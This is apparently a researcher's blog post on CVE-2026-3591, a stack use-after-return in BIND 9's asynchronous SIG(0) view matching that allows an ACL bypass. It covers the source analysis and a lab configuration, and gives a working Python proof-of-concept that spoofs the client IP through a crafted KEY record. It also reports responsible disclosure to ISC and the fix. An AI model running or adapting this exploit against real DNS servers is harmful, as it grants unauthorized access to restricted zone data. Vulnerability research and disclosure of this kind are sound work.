---
layout: post
title:  "CVE-2026-3591: A stack use-after-return in BIND 9's named server allows an ACL bypass"
date:   2026-11-09 00:00:00 +0000
categories: research
description: "How I found and exploited a stale stack pointer in asynchronous SIG(0) verification to trigger incorrect DNS view selection."
---

## Inspecting the code

Before reading this, I recommend reading [my previous post on CVE-2026-5946]({% post_url 2026-10-30-bind9-crash %}).

`named` handles incoming request events from the socket using `ns_client_request`. This function sets up `ns_client_t *client`, parses the DNS message using `dns_message_parse`, and calls `ns_client_setup_view`.

```c
/*
 * Handle an incoming request event from the socket (UDP case)
 * or tcpmsg (TCP case).
 */
void
ns_client_request(isc_nmhandle_t *handle, isc_result_t eresult,
		  isc_region_t *region, void *arg) {
    ns_client_t *client = NULL;
	isc_result_t result;
	dns_rdataset_t *opt = NULL;
	isc_netaddr_t netaddr;
	/* [snipped] */

    client->inner.peeraddr = isc_nmhandle_peeraddr(handle);
	client->inner.peeraddr_valid = true;

	/* [snipped] */

	isc_netaddr_fromsockaddr(&netaddr, &client->inner.peeraddr);

    /* [snipped] */

	/*
	 * Offload view matching only if we are going to check a SIG(0)
	 * signature.
	 */
	client->inner.async = (client->message->tsigkey == NULL &&
			       client->message->tsig == NULL &&
			       client->message->sig0 != NULL);

	result = ns_client_setup_view(client, &netaddr);
	if (result == DNS_R_WAIT) {
		return;
	}

	ns_client_request_continue(client);
}
```

`ns_client_setup_view` finds a matching view for the current client request. In `named`, a view is an isolation mechanism that allows a DNS server to behave differently and present different zone data depending on who is asking. For example, you could have a setup with a _guest view_ and a _trusted view_. Clients in one IP range receive answers from the former, while clients in a different, "trusted" IP range receive answers from the latter. You can read more [here](https://kb.isc.org/docs/aa-00851): "One way to think about multiple views is as if each view were its own instance of BIND, with a fancy multiplexer in front of them all that determines which instance will receive each incoming request packet". `ns_client_setup_view` is exactly that multiplexer.

There is an interesting comment before the call, though. It tells us that if the DNS message is signed using `SIG(0)`, we need to offload signature checking to a separate thread because it's an expensive operation. `SIG(0)` is a way to authenticate DNS messages by providing a signature at the end of the additional section.

Looking deeper, `ns_client_setup_view` calls `client->manager->sctx->matchingview(...)`, which is set to `get_matching_view` during server initialization in `ns_server_create`.

```c
static isc_result_t
ns_client_setup_view(ns_client_t *client, isc_netaddr_t *netaddr) {
	/* [snipped] */

	result = client->manager->sctx->matchingview(
		netaddr, &client->inner.destaddr, client->message,
		client->manager->aclenv, client->manager->sctx,
		client->inner.async ? client->manager->loop : NULL,
		ns_client_request_continue, client, &client->inner.sigresult,
		&client->inner.viewmatchresult, &client->inner.view);

	/* Async mode. */
	if (result == DNS_R_WAIT) {
		INSIST(client->inner.async == true);
		return DNS_R_WAIT;
	}

	/* [snipped] */

	return result;
}
```

`ns_client_request_continue` is passed as a callback to run when view matching is complete. `get_matching_view` calls `result = dns_message_checksig_async(message, view, loop, get_matching_view_continue, mvctx);`, passing `get_matching_view_continue` as the callback for signature verification.

`get_matching_view_continue` checks whether the client matches the current `mvctx->view` by calling `dns_acl_allowed`. If a match is found, it finishes with `get_matching_view_done`. If not, it advances through the linked list of views and starts another round of `dns_message_checksig_async`, again using `get_matching_view_continue` as the callback.

```c
/*%
 * Find a view that matches the source and destination addresses of a query.
 */
static isc_result_t
get_matching_view(isc_netaddr_t *srcaddr, isc_netaddr_t *destaddr,
		  dns_message_t *message, dns_aclenv_t *env, ns_server_t *sctx,
		  isc_loop_t *loop, isc_job_cb cb, void *cbarg,
		  isc_result_t *sigresult, isc_result_t *viewmatchresult,
		  dns_view_t **viewp) {
	/* [snipped] */

	matching_view_ctx_t *mvctx = isc_mem_get(message->mctx, sizeof(*mvctx));
	*mvctx = (matching_view_ctx_t){
		.srcaddr = srcaddr,
		.destaddr = destaddr,
		.env = env,
		.cb = cb,
		.cbarg = cbarg,
		.sigresult = sigresult,
		.viewmatchresult = viewmatchresult,
		.quota_result = ISC_R_UNSET,
		.viewp = viewp,
	};
	ns_server_attach(sctx, &mvctx->sctx);
	isc_loop_attach(loop, &mvctx->loop);
	dns_message_attach(message, &mvctx->message);

	/* [snipped] */

	dns_view_attach(view, &mvctx->view);
	result = dns_message_checksig_async(message, view, loop,
					    get_matching_view_continue, mvctx);
	INSIST(result == DNS_R_WAIT);

	return DNS_R_WAIT;
}
```

```c
static void
get_matching_view_continue(void *cbarg, isc_result_t result) {
	/* [snipped] */

	if (dns_acl_allowed(mvctx->srcaddr, tsig, mvctx->view->matchclients,
			    mvctx->env) &&
	    dns_acl_allowed(mvctx->destaddr, tsig,
			    mvctx->view->matchdestinations, mvctx->env) &&
	    !(mvctx->view->matchrecursiveonly &&
	      (mvctx->message->flags & DNS_MESSAGEFLAG_RD) == 0))
	{
		/*
		 * A matching view is found.
		 */
		*mvctx->viewmatchresult = ISC_R_SUCCESS;
		get_matching_view_done(cbarg);
		return;
	}

	dns_message_resetsig(mvctx->message);

	view = get_matching_view_next(mvctx->view, mvctx->message->rdclass);
	dns_view_detach(&mvctx->view);
	if (view != NULL) {
		/*
		 * Try the next view.
		 */
		dns_view_attach(view, &mvctx->view);
		result = dns_message_checksig_async(
			mvctx->message, view, mvctx->loop,
			get_matching_view_continue, mvctx);
		INSIST(result == DNS_R_WAIT);
		return;
	}

	/*
	 * No matching view is found.
	 */
	*mvctx->viewmatchresult = ISC_R_NOTFOUND;
	get_matching_view_done(cbarg);
}
```

Note that signature checking depends on the view because each view can have its own trusted keys and configuration. That's why the code calls `dns_message_checksig_async` for each view: to reverify the signature against that view.

## The bug

**Pause and see if you can spot the bug yourself!** It's hidden in the code snippets I've covered so far. Can you see it?

This post's title hints at it. Look at `isc_netaddr_t netaddr` in `ns_client_request`. It's a stack variable whose address is later passed to `ns_client_setup_view(client, &netaddr);`. This function passes the pointer to `get_matching_view` as the `srcaddr` argument, which is needed for the `dns_acl_allowed` checks. However, `get_matching_view_continue` runs asynchronously, so `ns_client_request` could have returned long before signature verification and view matching finish. At that point, `netaddr` is out of scope, and its stack memory may have been reused.

Now `dns_acl_match` will check stack junk instead of the client's actual IP address. Consider a setup similar to [this example](https://kb.isc.org/docs/aa-00851#example-1-a-single-server-no-zones-in-common).

_named.conf_

```conf
view "guest" {
    match-clients { 192.0.2.0/24; }; // Guest's subnet
    recursion no;
    // ... provides guest zones ...
};

view "main" {
    match-clients { any; };
    recursion yes;
    // ... provides trusted main zones ...
};
```

The guest's IP address will no longer match `192.0.2.0/24`, so the selected view will be "main", allowing a guest to access "trusted" zones.

## The *better* bug

As you can see, the scenario above is a bit contrived. It would be more OP if we could replace the stack junk with an arbitrary IP address, letting us select any view we want (if matching is based on IP addresses). For this, we need to find a code path that stores user-controlled data on the stack, overlaps the memory referenced by the stale `netaddr` pointer, and runs before `get_matching_view_continue` performs view selection.

Our best bet would be a function that parses DNS data we send and stores something on the stack. After some digging (and prompting), I found that `generic_fromwire_key` does exactly that. This function parses a `KEY` record from wire format and stores it in another buffer. What's interesting is that when `algorithm == DNS_KEYALG_PRIVATEDNS || algorithm == DNS_KEYALG_PRIVATEOID`, it calls `check_private(&b, algorithm)`. `check_private` validates the DNS name labels and stores the data in `dns_fixedname_t fixed;`. It's perfect because `dns_fixedname_t` contains a raw buffer stored on the stack.

```c
static isc_result_t
check_private(isc_buffer_t *source, dns_secalg_t alg) {
	isc_region_t sr;
	if (alg == DNS_KEYALG_PRIVATEDNS) {
		dns_fixedname_t fixed;

		RETERR(dns_name_fromwire(dns_fixedname_initname(&fixed), source,
					 NULL, NULL));
	} else if (alg == DNS_KEYALG_PRIVATEOID) {
		/* [snipped] */
	}
	return ISC_R_SUCCESS;
}
```

So the plan is:

- Have thread 0 perform view selection and thread 1 overwrite the stack junk when calling `check_private`.
- Thread 0 calls `ns_client_request`, then delegates to `ns_client_setup_view` for asynchronous processing. Once `ns_client_request` returns, the pointer to `netaddr` is stale.
- Thread 1 must call `ns_client_request` before thread 0 calls it, so that thread 1's real IP address does not overwrite the stale `netaddr`.
- Thread 1 must call `check_private` after thread 0's `ns_client_request` returns, but before thread 0's `get_matching_view_continue` runs, so that it overwrites the stale `netaddr` with our arbitrary IP address.

Therefore, the desired race order is:

```
thread 1: ns_client_request
thread 0: ns_client_request
thread 1: check_private
thread 0: get_matching_view_continue
```

## Building the exploit

This is a rather delicate race window because we also need thread 1's `check_private` stack frame to overlap the memory referenced by thread 0's stale `netaddr` pointer. Specifically, `fixed.data` must overlap with `netaddr` so that we can fill this buffer with a fake `isc_netaddr_t` struct.

To debug the exploit, I used this GDB script:

```gdb
cd <WORKDIR>
set args -g -f -n 1 -c named.conf
set breakpoint pending on

break ../lib/ns/client.c:1869
commands
  silent
  printf "request tid=%d netaddr=%p family=%u ip=%08x attrs=%x\n", \
    isc_tid(), &netaddr, netaddr.family, netaddr.type.in.s_addr, \
    client->inner.attributes
  continue
end

break ../lib/dns/rdata.c:591
commands
  silent
  printf "private-name tid=%d fixed=%p data=%p\n", \
    isc_tid(), &fixed, fixed.data
  #x/30gx &fixed.data

  continue
end

break ../bin/named/server.c:9318
commands
  silent
  printf "ACL tid=%d srcaddr=%p family=%u ip=%08x zone=%u\n", \
    isc_tid(), mvctx->srcaddr, mvctx->srcaddr->family, \
    mvctx->srcaddr->type.in.s_addr, mvctx->srcaddr->zone
  #x/20gx mvctx->srcaddr
  continue
end
```

As you can see, it logs, among other things, the stale stack address of `netaddr`, the stack address of `fixed.data`, and the stale `mvctx->srcaddr` pointer used in `dns_acl_allowed`. This lets us check whether we managed to spoof the IP address.

After some trial and error, I found that the closest we can get `fixed.data` to `netaddr` is 0x30 bytes away when we send the `KEY` record over TCP. Sending it over UDP would not even place it in the same stack frame. This makes sense because `check_private` is deeper in the call stack than `ns_client_request`.

So the final plan is as follows:

- Send a DNS request with a `SIG(0)` signature over UDP, but don't wait for the answer.
- Send a `KEY` record with `DNS_KEYALG_PRIVATEDNS` over TCP, triggering `check_private` and overwriting the memory referenced by the stale `netaddr` pointer with our fake IP address. We hope this happens before the first thread's `get_matching_view_continue` is called.
- Wait for the first thread's response and voilà: we have bypassed the ACL and selected a view of our choice.

For the lab setup, I used the following config:

_named.conf_

```conf
options {
    directory "<WORKDIR>";
    listen-on port 6767 { any; };
};

acl guest {
    127.0.0.1;
};

acl trusted {
    172.28.31.99;
};

view "internal" {
    match-clients { trusted; };
    zone "example.com" {
        type master;
        file "db.example.com.internal";
    };
};

view "guest" {
    match-clients { guest; };
    zone "example.com" {
        type master;
        file "db.example.com";
    };
};
```

_db.example.com_

```dns
; base zone file for example.com
$TTL 2d    ; default TTL for zone
$ORIGIN example.com. ; base domain-name
; Start of Authority RR defining the key characteristics of the zone (domain)
@         IN      SOA   ns1.example.com. hostmaster.example.com. (
                                2003080800 ; serial number
                                12h        ; refresh
                                15m        ; update retry
                                4d         ; expiry
                                2h         ; minimum
                                )
; name server RR for the domain
           IN      NS      ns1.example.com.

ns1        IN      A       192.168.254.2

mykey.example.com. IN KEY 512 3 8 <THE KEY RECORD>
```

_db.example.com.internal_

```dns
; base zone file for example.com
$TTL 2d    ; default TTL for zone
$ORIGIN example.com. ; base domain-name
; Start of Authority RR defining the key characteristics of the zone (domain)
@         IN      SOA   ns1.example.com. hostmaster.example.com. (
                                2003080800 ; serial number
                                12h        ; refresh
                                15m        ; update retry
                                4d         ; expiry
                                2h         ; minimum
                                )
; name server RR for the domain
           IN      NS      ns1.example.com.

ns1        IN      A       192.168.254.7
internal   IN      A       192.168.1.100
internal   IN      TXT     "DCTF{testflag}"

mykey.example.com. IN KEY 512 3 8 <THE KEY RECORD>
```

The goal is to have a guest host extract the TXT record from the internal view by spoofing its IP address as `172.28.31.99`.

And here is the PoC:

```python
import os

import dns.message
import dns.query
import dns.name
import dns.rdatatype
import dns.rdataclass
import dns.rrset
import dns.dnssec
import time
import base64
import sys
import struct
from cryptography.hazmat.primitives.asymmetric import rsa, padding
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.backends import default_backend
import threading
import socket
from pathlib import Path

HOST = "127.0.0.1"
# HOST = "172.28.31.53"
PORT = 6767
SPOOFED_IP = "172.28.31.99"
SPOOFED_IP_BYTES = socket.inet_aton(SPOOFED_IP)
print(f"spoofed IP: {SPOOFED_IP_BYTES.hex()}")

def publisher_key_tag(filename="/keys/publisher.key"):
    fields = Path(filename).read_text().split()
    i = fields.index("KEY")

    flags, protocol, algorithm = fields[i + 1:i + 4]
    public_key = "".join(fields[i + 4:])
    rdata_text = f"{flags} {protocol} {algorithm} {public_key}"

    key = dns.rdata.from_text(
        dns.rdataclass.IN,
        dns.rdatatype.DNSKEY,
        rdata_text,
    )
    return dns.dnssec.key_id(key)

def load_bind_private_key(filename):
    data = {}
    with open(filename, 'r') as f:
        lines = f.readlines()
        for line in lines:
            key, value = line.split(':', 1)
            data[key.strip()] = value.strip()

    def b64int(k):
        return int.from_bytes(base64.b64decode(data[k]), byteorder='big')

    rsa_key = rsa.RSAPrivateNumbers(
        p=b64int('Prime1'),
        q=b64int('Prime2'),
        d=b64int('PrivateExponent'),
        dmp1=b64int('Exponent1'),
        dmq1=b64int('Exponent2'),
        iqmp=b64int('Coefficient'),
        public_numbers=rsa.RSAPublicNumbers(
            e=b64int('PublicExponent'),
            n=b64int('Modulus')
        )
    ).private_key(default_backend())

    return rsa_key

def send_dns_async(query, host, port=53):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.connect((host, port))

    def receive():
        try:
            data = sock.recv(65535)
            response = dns.message.from_wire(data)
            print(f"\nDNS response:\n{response}")
        except Exception as e:
            print(f"Receive error: {e}")
        finally:
            sock.close()

    receiver = threading.Thread(target=receive)
    receiver.start()

def send_sig0_query(key_file, key_name_str):
    print("[send_sig0_query]")
    private_key = load_bind_private_key(key_file)
    key_tag = publisher_key_tag(key_file.replace('.private', '.key'))

    qname = dns.name.from_text("internal.example.com.")
    query = dns.message.make_query(qname, dns.rdatatype.TXT)
    query.flags |= dns.flags.RD

    msg_bytes = query.to_wire()

    # SIG(0) Constants
    now = int(time.time())
    expiration = now + 3600
    inception = now - 3600
    signer_name = dns.name.from_text(key_name_str)

    # construct SIG RDATA header (0=SIG(0), 8=RSASHA256, 0=Labels)
    sig_rdata_header = struct.pack("!HBBIIIH", 
        0, 8, 0, 0, expiration, inception, key_tag
    )

    sig_rdata_pre_sig = sig_rdata_header + signer_name.to_wire()

    # sign
    signature = private_key.sign(
        sig_rdata_pre_sig + msg_bytes,
        padding.PKCS1v15(),
        hashes.SHA256()
    )

    # create the SIG RR
    full_sig_rdata = sig_rdata_pre_sig + signature
    sig_rr = dns.rdata.from_wire(dns.rdataclass.ANY, dns.rdatatype.SIG, full_sig_rdata, 0, len(full_sig_rdata))
    sig_rrset = dns.rrset.from_rdata(dns.name.root, 0, sig_rr)
    query.additional.append(sig_rrset)

    # send without waiting for response
    def thread_recv(sock):
        data = sock.recv(65535)
        response = dns.message.from_wire(data)
        if "DCTF" in str(response.answer):
            print(f"\nDNS response:\n{response}")
            print("found flag!!")
            os._exit(0)
        print(f"\nDNS response:\n{response}")
        sock.close()

    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        t = threading.Thread(target=thread_recv, args=(sock,))
        sock.sendto(query.to_wire(), (HOST, PORT))
        t.start()

def send_key_query():
    print("[send_key_query]")
    query = dns.message.make_query("example.com.", dns.rdatatype.KEY)
    query.flags |= dns.flags.RD

    flags = 256
    protocol = 3
    algorithm = 253
    ip_struct_payload = bytes.fromhex("02000000") + SPOOFED_IP_BYTES + b"\x00" * 24
    # public_key needs to be in wire format
    public_key = b"\x2e" + b"A" * 0x2e + bytes([len(ip_struct_payload)]) + ip_struct_payload + b"\x00"
    # KEY RDATA: flags (2 bytes), protocol (1), algorithm (1), key
    rdata = struct.pack("!HBB", flags, protocol, algorithm) + public_key

    # RFC 3597 generic RDATA representation
    generic_rdata = rf"\# {len(rdata)} {rdata.hex()}"

    key_rrset = dns.rrset.from_text(
        "example.com.",
        3600,
        dns.rdataclass.IN,
        dns.rdatatype.KEY,
        generic_rdata,
    )

    query.additional.append(key_rrset)

    response = dns.query.tcp(query, HOST, port=PORT, timeout=100.0)
    print(response)
    
while True:
    send_sig0_query(sys.argv[2], sys.argv[1]) # key_name, key_file
    send_key_query()
```

The GDB logs show the following:

```
request tid=0 netaddr=0x7fffffff9440 family=2 ip=0100007f attrs=0 -> UDP SIG(0) TXT query

request tid=0 netaddr=0x7fffffff99b0 family=2 ip=0100007f attrs=1 -> TCP KEY query

private-name tid=0 fixed=0x7fffffff9390 data=0x7fffffff9410 -> check_private called, fixed.data overlaps with stale netaddr

ACL tid=0 srcaddr=0x7fffffff9440 family=2 ip=631f1cac zone=0 -> get_matching_view_continue called, overwritten netaddr used in dns_acl_allowed
```

For demo purposes, I only used 1 worker thread.

## Conclusion

Finding the bug wasn't too hard, but exploiting it was tricky. Finding the right timing to control the stale stack bytes was like looking for a needle in a haystack. I reported this bug to ISC on February 17, 2026, and it is now fixed (obviously). The fix is simple: just pass the `isc_netaddr_t` by value instead of by reference.

![aura](/img/cve-2026-3591-writeup/image.png)

You can read the issue timeline at [ISC's GitLab](https://gitlab.isc.org/isc-projects/bind9/-/work_items/5754).

You can also read [ISC's advisory for CVE-2026-3591](https://kb.isc.org/docs/cve-2026-3591).
